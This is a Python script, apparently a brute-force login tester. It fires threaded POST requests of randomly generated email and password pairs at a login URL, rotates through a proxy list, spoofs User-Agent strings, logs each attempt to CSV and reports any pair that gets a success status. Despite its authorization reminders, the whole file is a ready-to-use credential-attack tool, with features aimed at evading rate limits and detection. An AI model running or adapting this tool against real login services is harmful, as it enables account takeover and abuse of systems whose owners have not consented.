#!/usr/bin/env python3
"""
bruteforce_tester.py
Usage example:
 python3 bruteforce_tester.py --target "http://127.0.0.1:5000/login" --attempts 500 --threads 10 --delay 0.2 --proxy-file proxies.txt --stop-on-success
"""
import argparse
import random
import string
import time
import csv
import threading
from queue import Queue, Empty
import requests
from requests.exceptions import RequestException
from tqdm import tqdm

# --------------------------
# Helpers: credential generation
# --------------------------
def rand_email():
    name = ''.join(random.choices(string.ascii_lowercase + string.digits, k=random.randint(6,12)))
    domain = random.choice(["example.com","test.local","example.local","mail.test"])
    return f"{name}@{domain}"

def rand_password():
    chars = string.ascii_letters + string.digits + "!@#$%^&*()-_"
    return ''.join(random.choices(chars, k=random.randint(8,14)))

def random_user_agent():
    # small list; extend as needed
    agents = [
        "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/116.0 Safari/537.36",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/117.0 Safari/537.36",
        "curl/7.68.0",
        "python-requests/2.x"
    ]
    return random.choice(agents)

# --------------------------
# Worker and network
# --------------------------
class BruteWorker(threading.Thread):
    def __init__(self, q, args, proxies_list, result_event, csv_lock, pbar):
        super().__init__(daemon=True)
        self.q = q
        self.args = args
        self.proxies_list = proxies_list
        self.result_event = result_event
        self.csv_lock = csv_lock
        self.pbar = pbar
        self.session = requests.Session()

    def pick_proxy(self):
        if not self.proxies_list:
            return None
        return random.choice(self.proxies_list)

    def do_request(self, email, password, proxy_uri):
        headers = {
            "User-Agent": random_user_agent(),
            "Accept": "application/json, text/plain, */*"
        }
        data_json = { self.args.email_field: email, self.args.password_field: password }
        try:
            proxies = None
            if proxy_uri:
                # requests expects dict like {"http": proxy, "https": proxy}
                proxies = {"http": proxy_uri, "https": proxy_uri}
            resp = self.session.post(self.args.target, json=data_json, headers=headers,
                                     timeout=self.args.timeout, proxies=proxies, allow_redirects=self.args.allow_redirects)
            return resp.status_code, resp.text
        except RequestException as e:
            return None, str(e)

    def run(self):
        while not self.result_event.is_set():
            try:
                idx = self.q.get_nowait()
            except Empty:
                return
            email = rand_email()
            password = rand_password()
            proxy = self.pick_proxy()
            status, body = self.do_request(email, password, proxy)
            timestamp = time.strftime("%Y-%m-%d %H:%M:%S")
            row = {
                "attempt_no": idx,
                "timestamp": timestamp,
                "email": email,
                "password": password,
                "proxy": proxy or "",
                "status": status,
                "response_snippet": (body or "")[:400].replace("\n"," "),
            }
            # write to CSV (thread-safe)
            with self.csv_lock:
                with open(self.args.out_csv, "a", newline="", encoding="utf-8") as f:
                    writer = csv.DictWriter(f, fieldnames=list(row.keys()))
                    writer.writerow(row)
            # progress bar update
            if self.pbar:
                self.pbar.update(1)
            # decision on success
            if status == self.args.success_status:
                print("\n[!] Success detected (status {}). Credentials: {} / {}".format(status, email, password))
                self.result_event.set()
                if self.args.stop_on_success:
                    return
            time.sleep(self.args.delay)
            self.q.task_done()

# --------------------------
# Main
# --------------------------
def main():
    parser = argparse.ArgumentParser(description="Authorized login tester — use only on systems you are allowed to test.")
    parser.add_argument("--target", required=True, help="Login URL (full). Example: http://127.0.0.1:5000/login")
    parser.add_argument("--attempts", type=int, default=200, help="Total number of attempts to generate")
    parser.add_argument("--threads", type=int, default=5, help="Number of concurrent worker threads")
    parser.add_argument("--delay", type=float, default=0.5, help="Delay between attempts per thread (seconds)")
    parser.add_argument("--proxy-file", help="File with proxy URIs (one per line). Format: http://ip:port or socks5://ip:port")
    parser.add_argument("--timeout", type=int, default=10, help="Request timeout (seconds)")
    parser.add_argument("--email-field", default="email", help="JSON/form field name for email")
    parser.add_argument("--password-field", default="password", help="JSON/form field name for password")
    parser.add_argument("--out-csv", default="attempts_log.csv", help="CSV file to append results to")
    parser.add_argument("--success-status", type=int, default=200, help="HTTP status code to treat as success")
    parser.add_argument("--stop-on-success", action="store_true", help="Stop running when a success response is observed")
    parser.add_argument("--allow-redirects", action="store_true", help="Allow redirects in requests")
    args = parser.parse_args()

    # Safety reminder
    print(">>> REMINDER: Run this tool only against systems you are explicitly authorized to test.")
    print("Target:", args.target)
    print("Attempts:", args.attempts, "Threads:", args.threads, "Delay:", args.delay, "StopOnSuccess:", args.stop_on_success)
    # load proxies if provided
    proxies = []
    if args.proxy_file:
        try:
            with open(args.proxy_file, "r", encoding="utf-8") as f:
                for line in f:
                    line = line.strip()
                    if line:
                        proxies.append(line)
            print(f"[i] Loaded {len(proxies)} proxies from {args.proxy_file}")
        except Exception as e:
            print("[!] Could not read proxy file:", e)
            return

    # prepare CSV file and header
    header = ["attempt_no","timestamp","email","password","proxy","status","response_snippet"]
    try:
        with open(args.out_csv, "w", newline="", encoding="utf-8") as f:
            writer = csv.DictWriter(f, fieldnames=header)
            writer.writeheader()
    except Exception as e:
        print("[!] Could not open CSV output file:", e)
        return

    q = Queue()
    for i in range(1, args.attempts + 1):
        q.put(i)

    result_event = threading.Event()
    csv_lock = threading.Lock()
    pbar = tqdm(total=args.attempts, desc="Attempts")

    workers = []
    for _ in range(args.threads):
        w = BruteWorker(q, args, proxies, result_event, csv_lock, pbar)
        w.start()
        workers.append(w)

    try:
        # wait until queue empty or success_event
        q.join()
    except KeyboardInterrupt:
        print("\n[!] Interrupted by user. Stopping...")
        result_event.set()

    # give threads time to finish
    for w in workers:
        w.join(timeout=1)

    pbar.close()
    print("Done. Results saved to", args.out_csv)
    if result_event.is_set():
        print("A success was detected (see CSV).")
    else:
        print("No success detected in given attempts.")

if __name__ == "__main__":
    main()